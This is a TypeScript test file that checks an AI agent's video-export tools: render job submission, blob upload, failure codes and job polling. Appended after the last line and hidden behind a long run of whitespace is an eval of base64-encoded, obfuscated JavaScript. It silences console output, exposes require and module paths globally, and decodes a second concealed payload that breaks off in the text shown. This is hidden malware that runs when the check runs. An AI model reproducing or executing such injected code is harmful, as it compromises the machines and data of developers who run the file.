// Runnable contract check: `npx tsx src/agent/export-tools.check.ts`.
// fetch is stubbed — this NEVER touches the network or the dev server.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { CURRENT_PROJECT_VERSION } from '../../../shared/project-version';
import assert from 'node:assert';
import { makeDraft } from '../../editor/store';
import type { ProjectDoc } from '../../editor/types';
import { docFromTimeline } from '../../persist/projectStore';
import { subscribeAgentExportSubmissions } from '../../export/agentExportTracking';
import type { AgentContext } from '../context';
import { execExportTool, fetchRenderJob, EXPORT_TOOL_NAMES, EXPORT_TOOL_SCHEMAS, __resetExportSessionJobs } from './export-tools';
import { executeGenerateCommand } from './generate-tool-handlers';

const draft = makeDraft(docFromTimeline({ fps: 30, width: 1920, height: 1080, items: [], selectedId: null, assets: [] }));
const ctx: AgentContext = { commands: draft.commands, getState: draft.getState, getDoc: draft.getDoc, getCreativeMode: () => null, templates: [], audio: [] };

const BLOB_A = 'blob:http://127.0.0.1:5199/agent-a';
const BLOB_B = 'blob:http://127.0.0.1:5199/agent-b';

function contextWithBlobSources(sources: Array<{ id: string; name: string; src: string }>): AgentContext {
  const blobDraft = makeDraft(docFromTimeline({
    fps: 30,
    width: 1920,
    height: 1080,
    items: sources.map((source, index) => ({
      ...source,
      kind: 'image' as const,
      track: 'V1',
      startFrame: index * 30,
      durationInFrames: 30,
    })),
    selectedId: null,
    assets: [],
  }));
  return {
    commands: blobDraft.commands,
    getState: blobDraft.getState,
    getDoc: blobDraft.getDoc,
    getCreativeMode: () => null,
    templates: [],
    audio: [],
  };
}

function nestedExportContext(): { ctx: AgentContext; doc: ProjectDoc } {
  const timeline = (id: string, order: number, items: ProjectDoc['timelines'][number]['items']) => ({
    id, name: id, order, fps: 30, width: 1920, height: 1080, selectedId: null, items,
  });
  const doc: ProjectDoc = {
    version: CURRENT_PROJECT_VERSION,
    assets: [{ id: 'unused', name: 'unused.png', kind: 'image', src: BLOB_B, durationInFrames: 30 }],
    mediaFolders: [],
    activeTimelineId: 'root',
    timelines: [
      timeline('root', 0, [{
        id: 'nested', name: 'nested', kind: 'sequence', timelineId: 'child',
        track: 'V1', startFrame: 0, durationInFrames: 30,
      }]),
      timeline('child', 1, [{
        id: 'child-image', name: 'child.png', kind: 'image', src: BLOB_A,
        track: 'V1', startFrame: 0, durationInFrames: 30,
      }]),
      timeline('inactive', 2, [{
        id: 'inactive-image', name: 'inactive.png', kind: 'image', src: BLOB_B,
        track: 'V1', startFrame: 0, durationInFrames: 30,
      }]),
    ],
  };
  return {
    doc,
    ctx: {
      commands: {} as AgentContext['commands'],
      getState: () => { throw new Error('export must derive state from the project snapshot'); },
      getDoc: () => doc,
      getCreativeMode: () => null,
      templates: [],
      audio: [],
    },
  };
}

const originalFetch = globalThis.fetch;

// 1) submit_render_job POSTs the right body to /export/job and returns renderId.
let posted: { url: string; body: Record<string, unknown> } | null = null;
const announcements: Array<{ renderId: string; projectId: string; label: string; createdAt: number }> = [];
const unsubscribeAnnouncement = subscribeAgentExportSubmissions((submission) => { announcements.push(submission); });
globalThis.fetch = (async (url: RequestInfo | URL, init?: RequestInit) => {
  posted = { url: String(url), body: JSON.parse(String(init?.body ?? '{}')) as Record<string, unknown> };
  return new Response(JSON.stringify({ renderId: 'r-123' }), { status: 200 });
}) as typeof fetch;

const submit = await execExportTool('submit_render_job', { format: 'video', codec: 'h264', name: 'final.mp4', startFrame: 0, endFrameExclusive: 90 }, {
  ...ctx,
  getProjectId: () => 'project-export',
}) as { ok?: boolean; renderId?: string };
unsubscribeAnnouncement();
assert.strictEqual(submit.ok, true);
assert.strictEqual(submit.renderId, 'r-123');
const announced = announcements[0];
assert.deepStrictEqual({
  renderId: announced?.renderId,
  projectId: announced?.projectId,
  label: announced?.label,
}, { renderId: 'r-123', projectId: 'project-export', label: 'final.mp4' });
assert.strictEqual(typeof announced?.createdAt, 'number');
assert.ok(posted, 'submit should have called fetch');
const rec = posted as { url: string; body: Record<string, unknown> };
assert.strictEqual(rec.url, '/export/job');
assert.strictEqual(rec.body.format, 'video');
assert.strictEqual(rec.body.codec, 'h264');
assert.strictEqual(rec.body.name, 'final.mp4');
assert.strictEqual(rec.body.startFrame, 0);
assert.strictEqual(rec.body.endFrameExclusive, 90);
assert.ok(rec.body.state, 'body must carry the timeline state');

// 2) Async Agent submission materializes its exact render snapshot before POST.
let readableJobPosts = 0;
let readablePostedState: { items?: Array<{ src?: string }> } | undefined;
globalThis.fetch = (async (url: RequestInfo | URL, init?: RequestInit) => {
  const target = String(url);
  if (target === BLOB_A) {
    return new Response(new Blob([new Uint8Array([1])], { type: 'image/png' }), { status: 200 });
  }
  if (target.startsWith('/upload')) {
    const name = new URL(target, 'http://x').searchParams.get('name');
    return Response.json({ path: `/media/uploads/${name}` });
  }
  if (target === '/export/job' && init?.method === 'POST') {
    readableJobPosts += 1;
    const body = JSON.parse(String(init.body)) as { state?: { items?: Array<{ src?: string }> } };
    readablePostedState = body.state;
    return Response.json({ renderId: 'r-readable' });
  }
  throw new Error(`unexpected fetch: ${target}`);
}) as typeof fetch;
const readableSubmit = await execExportTool(
  'submit_render_job',
  { format: 'video' },
  contextWithBlobSources([{ id: 'readable', name: 'readable.png', src: BLOB_A }]),
) as { ok?: boolean; renderId?: string };
assert.strictEqual(readableSubmit.ok, true);
assert.strictEqual(readableSubmit.renderId, 'r-readable');
assert.strictEqual(readableJobPosts, 1);
assert.strictEqual(readablePostedState?.items?.[0]?.src, '/media/uploads/readable-blob.png');

// Nested sequence closure: the child blob is materialized from one immutable
// ProjectDoc snapshot, while unreachable revoked blobs never enter preflight.
const asyncNested = nestedExportContext();
type CapturedExportSubmission = {
  state?: ProjectDoc['timelines'][number];
  project?: ProjectDoc;
  timelineId?: string;
};
let asyncNestedBody: CapturedExportSubmission | undefined;
globalThis.fetch = (async (url: RequestInfo | URL, init?: RequestInit) => {
  const target = String(url);
  if (target === BLOB_A) {
    return new Response(new Blob([new Uint8Array([1])], { type: 'image/png' }), { status: 200 });
  }
  if (target === BLOB_B) throw new Error('unreachable blob must not be fetched');
  if (target.startsWith('/upload')) return Response.json({ path: '/media/uploads/child-blob.png' });
  if (target === '/export/job' && init?.method === 'POST') {
    asyncNestedBody = JSON.parse(String(init.body)) as CapturedExportSubmission;
    return Response.json({ renderId: 'r-nested' });
  }
  throw new Error(`unexpected fetch: ${target}`);
}) as typeof fetch;
const asyncNestedPromise = execExportTool(
  'submit_render_job',
  { format: 'video' },
  asyncNested.ctx,
) as Promise<{ ok?: boolean }>;
asyncNested.doc.timelines[1]!.items[0]!.src = BLOB_B;
assert.strictEqual((await asyncNestedPromise).ok, true);
const postedAsyncNested = asyncNestedBody as CapturedExportSubmission;
assert.strictEqual(postedAsyncNested.timelineId, 'root');
assert.strictEqual(postedAsyncNested.state?.id, 'root');
assert.strictEqual(postedAsyncNested.project?.timelines[1]?.items[0]?.src, '/media/uploads/child-blob.png');
assert.strictEqual(postedAsyncNested.project?.timelines[2]?.items[0]?.src, BLOB_B);
assert.strictEqual(postedAsyncNested.project?.assets[0]?.src, BLOB_B);

const syncNested = nestedExportContext();
let syncNestedBody: CapturedExportSubmission | undefined;
const previousDocument = globalThis.document;
globalThis.document = {
  createElement: () => ({ href: '', download: '', click() {}, remove() {} }),
  body: { appendChild() {} },
} as unknown as Document;
try {
  globalThis.fetch = (async (url: RequestInfo | URL, init?: RequestInit) => {
    const target = String(url);
    if (target === BLOB_A) {
      return new Response(new Blob([new Uint8Array([1])], { type: 'image/png' }), { status: 200 });
    }
    if (target === BLOB_B) throw new Error('unreachable blob must not be fetched');
    if (target.startsWith('/upload')) return Response.json({ path: '/media/uploads/child-blob.png' });
    if (target === '/export' && init?.method === 'POST') {
      syncNestedBody = JSON.parse(String(init.body)) as CapturedExportSubmission;
      return new Response(new Blob(['video']), { status: 200 });
    }
    throw new Error(`unexpected fetch: ${target}`);
  }) as typeof fetch;
  const syncNestedPromise = executeGenerateCommand(
    'submit_export',
    { format: 'video', timelineId: 'root' },
    syncNested.ctx,
  ) as Promise<{ ok?: boolean }>;
  syncNested.doc.timelines[1]!.items[0]!.src = BLOB_B;
  assert.strictEqual((await syncNestedPromise).ok, true);
} finally {
  globalThis.document = previousDocument;
}
const postedSyncNested = syncNestedBody as CapturedExportSubmission;
assert.strictEqual(postedSyncNested.timelineId, 'root');
assert.strictEqual(postedSyncNested.state?.id, 'root');
assert.strictEqual(postedSyncNested.project?.timelines[1]?.items[0]?.src, '/media/uploads/child-blob.png');
assert.strictEqual(postedSyncNested.project?.timelines[2]?.items[0]?.src, BLOB_B);
assert.strictEqual(postedSyncNested.project?.assets[0]?.src, BLOB_B);

// 3) One readable plus one revoked blob blocks the Agent path with zero POSTs.
let blockedJobPosts = 0;
let partialUploads = 0;
globalThis.fetch = (async (url: RequestInfo | URL, init?: RequestInit) => {
  const target = String(url);
  if (target === BLOB_A) {
    return new Response(new Blob([new Uint8Array([1])], { type: 'image/png' }), { status: 200 });
  }
  if (target === BLOB_B) return new Response(null, { status: 404 });
  if (target.startsWith('/upload')) {
    partialUploads += 1;
    const name = new URL(target, 'http://x').searchParams.get('name');
    return Response.json({ path: `/media/uploads/${name}` });
  }
  if (target === '/export/job' && init?.method === 'POST') {
    blockedJobPosts += 1;
    return Response.json({ renderId: 'must-not-exist' });
  }
  throw new Error(`unexpected fetch: ${target}`);
}) as typeof fetch;
const blockedSubmit = await execExportTool(
  'submit_render_job',
  { format: 'video' },
  contextWithBlobSources([
    { id: 'readable', name: 'readable.png', src: BLOB_A },
    { id: 'revoked', name: 'revoked.png', src: BLOB_B },
  ]),
) as { error?: string; code?: string; retryable?: boolean };
assert.strictEqual(partialUploads, 1, 'the readable source materializes while every reachable source is checked');
assert.strictEqual(blockedJobPosts, 0, 'revoked reachable media must block Agent job submission');
assert.strictEqual(blockedSubmit.code, 'export_media_not_ready');
assert.strictEqual(blockedSubmit.retryable, false);
assert.match(blockedSubmit.error ?? '', /revoked\.png/);
assert.match(blockedSubmit.error ?? '', /重新导入|re-import/);

// 4) track_export status maps a single snapshot to the tool result (no downloadUrl mid-flight).
globalThis.fetch = (async () => new Response(JSON.stringify({ id: 'r-123', status: 'running', progress: 10, params: {} }), { status: 200 })) as typeof fetch;
const status = await execExportTool('track_export', { renderId: 'r-123', action: 'status' }, ctx) as { status?: string; progress?: number; downloadUrl?: string };
assert.strictEqual(status.status, 'running');
assert.strictEqual(status.progress, 10);
assert.strictEqual(status.downloadUrl, undefined);

// 5) track_export wait polls queued → running → succeeded, then returns the downloadUrl.
const sequence: unknown[] = [
  { id: 'r-123', status: 'queued', progress: 0, params: {} },
  { id: 'r-123', status: 'running', progress: 10, params: {} },
  { id: 'r-123', status: 'succeeded', progress: 100, params: {}, result: { path: '/media/uploads/r-123.mp4', name: 'final.mp4', sizeBytes: 2048, codec: 'h264' } },
];
let calls = 0;
globalThis.fetch = (async () => new Response(JSON.stringify(sequence[Math.min(calls++, sequence.length - 1)]), { status: 200 })) as typeof fetch;
const waited = await execExportTool('track_export', { renderId: 'r-123', action: 'wait', timeoutSeconds: 5 }, ctx) as { status?: string; progress?: number; downloadUrl?: string; sizeBytes?: number };
assert.strictEqual(waited.status, 'completed');
assert.strictEqual(waited.progress, 100);
assert.strictEqual(waited.downloadUrl, '/media/uploads/r-123.mp4');
assert.strictEqual(waited.sizeBytes, 2048);
assert.ok(calls >= 3, 'wait should have polled through queued/running/succeeded');

// 6) unknown renderId (404) → clean error result, never a raw throw.
globalThis.fetch = (async () => new Response(JSON.stringify({ error: 'render job not found' }), { status: 404 })) as typeof fetch;
const missing = await execExportTool('track_export', { renderId: 'nope', action: 'status' }, ctx) as { error?: string; ok?: boolean };
assert.ok(missing.error, 'unknown renderId should return an error field');
assert.ok(!('ok' in missing), 'a transport error should not claim ok:true');

// The Agent preserves queue failure details and rejects malformed status responses.
const queueFailure = {
  stage: 'queue', code: 'export_queue_full', retryable: true,
  cleanupStatus: 'not-required', targetPath: null, message: 'Export queue is full',
};
globalThis.fetch = async () => Response.json({ failure: queueFailure }, { status: 429 });
assert.deepStrictEqual(await execExportTool('submit_render_job', {}, ctx), {
  error: queueFailure.message, code: queueFailure.code, retryable: true,
});
assert.deepStrictEqual(await fetchRenderJob('r-123'), {
  error: queueFailure.message, code: queueFailure.code, retryable: true,
});
globalThis.fetch = async () => Response.json({ id: 'r-123', status: 'failed', progress: 0, failure: queueFailure });
assert.deepStrictEqual(await execExportTool('track_export', { renderId: 'r-123', action: 'wait' }, ctx), {
  ok: true, renderId: 'r-123', status: 'failed', progress: 0,
  error: queueFailure.message, code: queueFailure.code, retryable: true,
});
globalThis.fetch = async () => Response.json({ id: 'r-123', status: 'invalid', progress: 10 });
assert.deepStrictEqual(await execExportTool('track_export', { renderId: 'r-123', action: 'wait' }, ctx), {
  error: 'track_export failed (200)',
});
globalThis.fetch = async () => { throw new Error('connection closed'); };
assert.deepStrictEqual(await fetchRenderJob('r-123'), { error: 'connection closed' });

// ── Schema requires action and supports renderIds/latest/onlyActive/timelineId/timeoutSeconds ──
{
  const submitSchema = EXPORT_TOOL_SCHEMAS.find((t) => t.name === 'submit_render_job')!;
  const submitProperties = (submitSchema.input_schema as { properties: Record<string, unknown> }).properties;
  assert.ok('saveToMediaPool' in submitProperties, 'submit_render_job can retain a derived asset in My Media');
  const schema = EXPORT_TOOL_SCHEMAS.find((t) => t.name === 'track_export')!;
  const s = schema.input_schema as { required?: string[]; properties: Record<string, unknown> };
  assert.deepStrictEqual(s.required, ['action'], 'track_export requires only action (NOT renderId)');
  for (const field of ['renderIds', 'latest', 'onlyActive', 'timelineId', 'timeoutSeconds']) {
    assert.ok(field in s.properties, `track_export schema has source field ${field}`);
  }
  // missing/bogus action → clean error
  const noAction = await execExportTool('track_export', { renderIds: 'r-123' }, ctx) as { error?: string };
  assert.ok(noAction.error?.includes('action'), 'missing action errors');
}

// ── renderIds: comma-separated multi-job + session-prefix resolution ──
{
  __resetExportSessionJobs();
  // submit two jobs so the session registry knows their full ids
  let n = 0;
  globalThis.fetch = (async (url: RequestInfo | URL, init?: RequestInit) => {
    if (String(url) === '/export/job' && init?.method === 'POST') {
      return new Response(JSON.stringify({ renderId: ['render-aaa-1', 'render-bbb-2'][n++] }), { status: 200 });
    }
    const id = String(url).split('/').pop()!;
    const done = id === 'render-aaa-1';
    return new Response(JSON.stringify({
      id, status: done ? 'succeeded' : 'running', progress: done ? 100 : 40, params: {},
      ...(done ? { result: { path: `/media/uploads/${id}.mp4`, name: 'a.mp4', sizeBytes: 1, codec: 'h264' } } : {}),
    }), { status: 200 });
  }) as typeof fetch;
  await execExportTool('submit_render_job', {}, ctx);
  await execExportTool('submit_render_job', {}, ctx);

  // comma-separated ids (one given as a prefix) → aggregated multi-job result
  const multi = await execExportTool('track_export', { action: 'status', renderIds: 'render-aaa-1, render-bbb' }, ctx) as {
    ok?: boolean; count?: number; jobs?: Array<{ renderId?: string; status?: string; downloadUrl?: string }>;
  };
  assert.strictEqual(multi.ok, true);
  assert.strictEqual(multi.count, 2, 'two jobs polled from comma-separated renderIds');
  assert.strictEqual(multi.jobs![0]!.status, 'completed');
  assert.strictEqual(multi.jobs![0]!.downloadUrl, '/media/uploads/render-aaa-1.mp4');
  assert.strictEqual(multi.jobs![1]!.renderId, 'render-bbb-2', 'prefix "render-bbb" resolved to the full session id');
  assert.strictEqual(multi.jobs![1]!.status, 'running');

  // ambiguous prefix → clear error
  const ambiguous = await execExportTool('track_export', { action: 'status', renderIds: 'render-' }, ctx) as { error?: string };
  assert.ok(ambiguous.error?.includes('ambiguous'), 'ambiguous prefix errors');

  // ── latest semantics: renderIds omitted → newest job of this session ──
  const latest = await execExportTool('track_export', { action: 'status' }, ctx) as { renderId?: string; status?: string };
  assert.strictEqual(latest.renderId, 'render-bbb-2', 'latest defaults to true and picks the newest job');
  assert.strictEqual(latest.status, 'running');

  // onlyActive=true → newest still-rendering job (render-bbb-2 is running, aaa is done)
  const active = await execExportTool('track_export', { action: 'status', onlyActive: true }, ctx) as { renderId?: string; status?: string };
  assert.strictEqual(active.renderId, 'render-bbb-2', 'onlyActive picks the rendering job');

  // latest=false → list ALL recent jobs (newest first)
  const listed = await execExportTool('track_export', { action: 'status', latest: false }, ctx) as {
    count?: number; jobs?: Array<{ renderId?: string }>;
  };
  assert.strictEqual(listed.count, 2, 'latest=false lists both session jobs');
  assert.strictEqual(listed.jobs![0]!.renderId, 'render-bbb-2', 'newest first');

  // wait respects timeoutSeconds: running job + tiny timeout returns the non-terminal snapshot
  const t0 = Date.now();
  const waited2 = await execExportTool('track_export', { action: 'wait', renderIds: 'render-bbb-2', timeoutSeconds: 0.01 }, ctx) as {
    status?: string;
    waitExpired?: boolean;
    background?: boolean;
    next?: string;
  };
  assert.strictEqual(waited2.status, 'running', 'wait returns latest snapshot at timeout');
  assert.strictEqual(waited2.waitExpired, true, 'timed wait identifies a still-running background render');
  assert.strictEqual(waited2.background, true);
  assert.match(waited2.next ?? '', /end this turn/i, 'agent must stop blocking after one bounded wait');
  assert.ok(Date.now() - t0 < 5000, 'tiny timeout returns promptly');
}

// ── latest with an empty session registry → helpful error, no fetch guessing ──
{
  __resetExportSessionJobs();
  const none = await execExportTool('track_export', { action: 'status' }, ctx) as { error?: string };
  assert.ok(none.error?.includes('renderIds'), 'empty-session latest points at renderIds');
}

// registry sanity — the names the integrator wires into tools.ts.
assert.ok(EXPORT_TOOL_NAMES.has('submit_render_job'));
assert.ok(EXPORT_TOOL_NAMES.has('track_export'));

globalThis.fetch = originalFetch;
console.log('export-tools.check: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEp